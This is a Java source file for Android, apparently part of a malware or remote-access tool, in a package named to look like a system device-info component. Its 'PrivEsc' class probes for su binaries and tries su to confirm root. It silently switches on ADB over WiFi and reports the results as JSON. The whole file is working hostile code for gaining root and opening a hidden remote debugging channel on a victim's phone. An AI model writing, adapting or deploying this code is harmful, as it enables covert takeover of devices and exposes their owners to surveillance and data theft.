package com.system.deviceinfo;

import android.content.Context;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.InputStreamReader;

public class PrivEsc {

    public static boolean checkRoot() {
        String[] paths = {
            "/system/app/Superuser.apk",
            "/system/xbin/su",
            "/system/bin/su",
            "/sbin/su",
            "/data/local/xbin/su",
            "/data/local/bin/su",
            "/data/local/su",
            "/system/sd/xbin/su",
            "/system/bin/failsafe/su",
            "/system/bin/.ext/.su",
            "/system/usr/we-need-root/su"
        };
        for (String path : paths) {
            if (new java.io.File(path).exists()) return true;
        }
        // 检查su命令
        try {
            Process p = Runtime.getRuntime().exec("which su");
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String line = r.readLine();
            return line != null && !line.isEmpty();
        } catch (Exception e) {}
        return false;
    }

    public static JSONObject attempt(Context ctx) {
        JSONObject result = new JSONObject();
        try {
            result.put("root_available", checkRoot());

            // 尝试su提权
            boolean suSuccess = trySu();
            result.put("su_success", suSuccess);

            // 启用ADB over WiFi
            boolean adbSuccess = enableAdbOverWifi();
            result.put("adb_wifi_enabled", adbSuccess);

            // 获取系统权限
            String systemPriv = getSystemPrivilege();
            result.put("system_privilege", systemPriv);

        } catch (Exception e) {
            try { result.put("error", e.getMessage()); } catch (Exception ex) {}
        }
        return result;
    }

    private static boolean trySu() {
        try {
            Process p = Runtime.getRuntime().exec("su");
            DataOutputStream os = new DataOutputStream(p.getOutputStream());
            os.writeBytes("id\n");
            os.writeBytes("exit\n");
            os.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
            String output = reader.readLine();
            p.waitFor();
            return output != null && output.contains("uid=0");
        } catch (Exception e) {}
        return false;
    }

    private static boolean enableAdbOverWifi() {
        try {
            // 尝试通过settings启用ADB over WiFi
            Process p = Runtime.getRuntime().exec(new String[]{"settings", "put", "global", "adb_wifi_enabled", "1"});
            p.waitFor();

            // 启动ADB over WiFi（需要系统权限）
            Process p2 = Runtime.getRuntime().exec("svc wifi enable");
            p2.waitFor();

            return true;
        } catch (Exception e) {}
        return false;
    }

    private static String getSystemPrivilege() {
        try {
            Process p = Runtime.getRuntime().exec("id");
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            return r.readLine();
        } catch (Exception e) {}
        return "unknown";
    }
}
